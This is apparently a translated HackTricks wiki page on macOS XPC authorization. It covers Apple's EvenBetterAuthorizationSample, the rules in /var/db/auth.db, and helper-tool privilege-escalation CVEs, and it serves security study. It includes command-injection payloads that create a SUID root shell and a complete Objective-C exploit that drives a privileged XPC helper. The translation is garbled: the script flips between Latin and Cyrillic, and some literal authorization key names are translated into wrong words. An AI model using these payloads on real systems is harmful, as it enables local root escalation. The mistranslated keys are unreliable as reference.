# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>XPC autorizacija u macOS-u

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC autorizacija

Apple takođe pruža drugi način da proveri da li povezani proces ima **dozvolu da pozove izloženu XPC metodu**.<sup>[[2]](#references)</sup>

Kada aplikacija treba da **izvršava radnje kao privilegovani korisnik**, umesto da pokreće aplikaciju kao privilegovani korisnik, obično instalira HelperTool kao XPC uslugu sa ovlašćenjima root korisnika, koju aplikacija može da pozove da bi izvršila te radnje. Međutim, aplikacija koja poziva uslugu treba da ima odgovarajuća ovlašćenja.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection uvek vraća YES

Primer možete pronaći u projektu [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). U datoteci `App/AppDelegate.m` pokušava da se **poveže** sa **HelperTool**. A u datoteci `HelperTool/HelperTool.m` funkcija **`shouldAcceptNewConnection`** **ne proverava** nijedan od prethodno navedenih uslova. Uvek vraća YES:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Više informacija o pravilnom podešavanju ove provere:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Prava aplikacije

Međutim, **prilikom pozivanja metode u okviru HelperTool-a ipak se obavlja određena autorizacija**.

Funkcija **`applicationDidFinishLaunching`** iz datoteke `App/AppDelegate.m` kreira praznu referencu autorizacije nakon pokretanja aplikacije. To bi uvek trebalo da uspe.\
Zatim će pokušati da **doda neka prava** toj referenci autorizacije pozivom funkcije `setupAuthorizationRights`:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Funkcija `setupAuthorizationRights` iz datoteke `Common/Common.m` čuva prava aplikacije u bazi podataka autorizacije `/var/db/auth.db`. Obratite pažnju na to da dodaje samo prava koja još nisu u bazi podataka:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Funkcija `enumerateRightsUsingBlock` služi za dobijanje dozvola aplikacija, koje su definisane u `commandInfo`:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

To znači da će se na kraju ovog postupka dozvole navedene u okviru `commandInfo` sačuvati u `/var/db/auth.db`. Za **svaku metodu** koja **zahteva autentifikaciju**, baza podataka sadrži **naziv dozvole** i **`kCommandKeyAuthRightDefault`**. Ovo poslednje **određuje ko može da dobije ovo pravo**.<sup>[[1]](#references)</sup>

Postoje različiti opsezi kojima se određuje ko može da pristupi nekom pravu. Neki od njih su definisani u datoteci [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (sve ih možete pronaći [ovde](https://www.dssw.co.uk/reference/authorization-rights/)), ali ukratko:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Naziv</th><th width="165">Vrednost</th><th>Opis</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Bilo ko</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Niko</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Trenutni korisnik mora biti administrator (u administratorskoj grupi)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Zatražite od korisnika da se autentifikuje.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Zatražite od korisnika da se autentifikuje. Mora biti administrator (u administratorskoj grupi)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Navedite pravila</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Navedite dodatne komentare sa desne strane</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Provera prava

U datoteci `HelperTool/HelperTool.m` funkcija **`readLicenseKeyAuthorization`** proverava da li je pozivalac ovlašćen da **izvrši tu metodu** tako što poziva funkciju **`checkAuthorization`**. Ova funkcija proverava da li **authData** koju je poslao proces pozivalac ima **ispravan format** , a zatim proverava **šta je potrebno da bi se dobilo pravo** na pozivanje konkretne metode. Ako sve prođe kako treba, **vraćeni `error` biće `nil`**:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Da bi **proverio uslove za dobijanje prava** za pozivanje te metode, `authorizationRightForCommand` proverava prethodno pomenuti objekat **`commandInfo`** . Zatim poziva **`AuthorizationCopyRights`** da proveri **da li pozivalac ima prava** da pozove funkciju (imajte u vidu da zastavice omogućavaju interakciju sa korisnikom).<sup>[[1]](#references)[[3]](#references)</sup>

U ovom slučaju, za pozivanje funkcije `readLicenseKeyAuthorization`, `kCommandKeyAuthRightDefault` je definisano kao `@kAuthorizationRuleClassAllow`. Dakle, **svako može da je pozove**.

### <span class="translation-source-anchor" id="db-information"></span>Informacije o bazi podataka

Pomenuto je da se ove informacije čuvaju u `/var/db/auth.db`. Sva sačuvana pravila možete da izlistate pomoću:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Zatim možete da proverite ko može da pristupi tom pravu pomoću:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Previše permisivna prava

**Sve konfiguracije dozvola** možete pronaći [**ovde**](https://www.dssw.co.uk/reference/authorization-rights/), ali kombinacije koje ne zahtevaju interakciju korisnika su:<sup>[[10]](#references)</sup>

1. **'аутентификуј-корисника': 'нетачно'**
   - Ovo je najdirektniji ključ. Ako je podešen na `false`, to znači da korisnik ne mora da se autentifikuje da bi dobio ovo pravo.
   - Koristi se **u kombinaciji s jednim od dva ključa ispod ili uz navođenje grupe** kojoj korisnik mora da pripada.
2. **'allow-root': 'тачно'**
   - Ako korisnik radi kao root korisnik (koji ima povišene dozvole), a ovaj ključ je podešen na `true`, root korisnik bi potencijalno mogao da dobije ovo pravo bez dodatne autentifikacije. Međutim, prelazak na status root korisnika obično već zahteva autentifikaciju, pa za većinu korisnika ovo nije scenario „bez autentifikacije“.
3. **'vlasnik-sesije': 'tačno'**
   - Ako je podešen na `true`, vlasnik sesije (trenutno prijavljeni korisnik) automatski bi dobio ovo pravo. Time se može zaobići dodatna autentifikacija ako je korisnik već prijavljen.
4. **'shared': 'true'**
   - Ovaj ključ ne dodeljuje prava bez autentifikacije. Umesto toga, ako je podešen na `true`, to znači da nakon autentifikacije prava može da se deli između više procesa, bez potrebe da se svaki od njih ponovo autentifikuje. Međutim, početno dodeljivanje prava i dalje bi zahtevalo autentifikaciju, osim ako se ne kombinuje s drugim ključevima, kao što je `'authenticate-user': 'false'`.

Možete [**da upotrebite ovu skriptu**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) da biste pronašli zanimljiva prava:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Studije slučaja zaobilaženja autorizacije

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Privilegovani Mach servis `com.acustica.HelperTool` prihvata svaku vezu, a njegova rutina `checkAuthorization:` poziva `AuthorizationCopyRights(NULL, …)`, pa prolazi bilo koji blob od 32 bajta. `executeCommand:authorization:withReply:` zatim prosleđuje nizove razdvojene zarezima, koje kontroliše napadač, u `NSTask` sa root privilegijama, što omogućava payload-e poput:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

лако створити SUID љуску са правима root корисника. Детаљи су у [овом тексту](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – помоћни програм за инсталацију Plugin Alliance**: Слушалац увек враћа YES, а исти образац са NULL вредношћу у `AuthorizationCopyRights` појављује се и у `checkAuthorization:`. Метод `exchangeAppWithReply:` двапут надовезује унос нападача у ниску за `system()`, па убацивање метакарактерâ љуске у `appPath` (нпр. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) омогућава извршавање кода са правима root корисника преко Mach услуге `com.plugin-alliance.pa-installationhelper`. Више информација [овде](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – помоћни програм Jamf Compliance Editor**: Покретање ревизије поставља `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, излаже Mach услугу `com.jamf.complianceeditor.helper`, и извози `-executeScriptAt:arguments:then:` без провере `AuthorizationExternalForm` позиваоца или његовог потписа кода. Једноставан експлоит креира празну референцу помоћу `AuthorizationCreate`, повезује се са `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` и позива метод за извршавање произвољних бинарних датотека са правима root корисника. Комплетне белешке о реверзном инжењерингу (и PoC) налазе се у [тексту Mykole Grymalyuk-а](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – помоћни програм FortiClient Mac**: FortiClient Mac верзије 7.0.0–7.0.14, 7.2.0–7.2.8 и 7.4.0–7.4.2 прихватале су посебно обликоване XPC поруке које су стизале до привилегованог помоћног програма без механизама за проверу овлашћења. Пошто је помоћни програм веровао сопственом привилегованом објекту `AuthorizationRef`, сваки локални корисник који је могао да шаље поруке услузи могао је да је наведе да изврши произвољне промене конфигурације или команде са правима root корисника. Детаљи су у [сажетку безбедносног упозорења компаније SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Савети за брзу тријажу

- Када апликација испоручује и графички интерфејс и помоћни програм, упоредите њихове захтеве за код и проверите да ли `shouldAcceptNewConnection` закључава слушалац помоћу `-setCodeSigningRequirement:` (или проверава `SecCodeCopySigningInformation`). Недостајуће провере обично доводе до случајева CWE-863, попут случаја са Jamf-ом. Брз увид изгледа овако:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Упоредите шта помоћни програм *мисли* да овлашћује са оним што клијент доставља. При реверзном инжењерингу поставите тачку прекида на `AuthorizationCopyRights` и потврдите да `AuthorizationRef` потиче од `AuthorizationCreateFromExternalForm` (доставио га је клијент), а не из сопственог привилегованог контекста помоћног програма; у супротном сте вероватно пронашли образац CWE-863 сличан претходним случајевима.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Реверзни инжењеринг ауторизације

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Провера да ли се користи EvenBetterAuthorization

Ако пронађете функцију: **`[HelperTool checkAuthorization:command:]`** , вероватно се у процесу користи претходно поменута шема за ауторизацију:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Ако ова функција позива API-је као што су `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` и `AuthorizationFree`, користи образац [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Проверите **`/var/db/auth.db`** да бисте утврдили да ли је могуће добити дозволе за позивање неке привилеговане радње без интеракције са корисником.

### <span class="translation-source-anchor" id="protocol-communication"></span>Комуникација протоколом

Затим треба да пронађете шему протокола да бисте могли да успоставите комуникацију са XPC услугом.

Funkcija **`shouldAcceptNewConnection`** označava protokol koji se izvozi:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

U ovom slučaju, isto je kao u primeru EvenBetterAuthorizationSample, [**pogledajte ovaj red**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Kada znamo naziv protokola koji se koristi, možemo da **izvezemo definiciju njegovog zaglavlja** pomoću:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Na kraju, treba samo da saznamo **naziv izložene Mach usluge** da bismo uspostavili komunikaciju s njom. Postoji nekoliko načina da to saznamo:

- U metodi **`[HelperTool init]`** , gde možete da vidite Mach uslugu koja se koristi:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- U plist datoteci za launchd:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Primer eksploatacije

U ovom primeru se kreira:

- Definicija protokola sa funkcijama
- Prazna autorizacija koja se koristi za zahtev za pristup
- Veza sa XPC uslugom
- Poziv funkcije ako je veza uspešno uspostavljena

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Ostali zloupotrebljeni pomoćni alati za XPC privilegije

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([kopija na GitHub-u](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — Usluge autorizacije](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Podizanje privilegija u Jamf Compliance Editor-u](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: Propust za podizanje privilegija u FortiClient-u za Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – Lokalno podizanje privilegija putem XPC usluge Acustica Audio HelperTool u Aquarius Desktop-u na macOS-u](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Lokalno podizanje privilegija putem XPC usluge Plugin Alliance InstallationHelper](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Podizanje privilegija u Apple EndpointSecurity okviru (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Appleov otvoreni kod — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Referenca za prava autorizacije (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
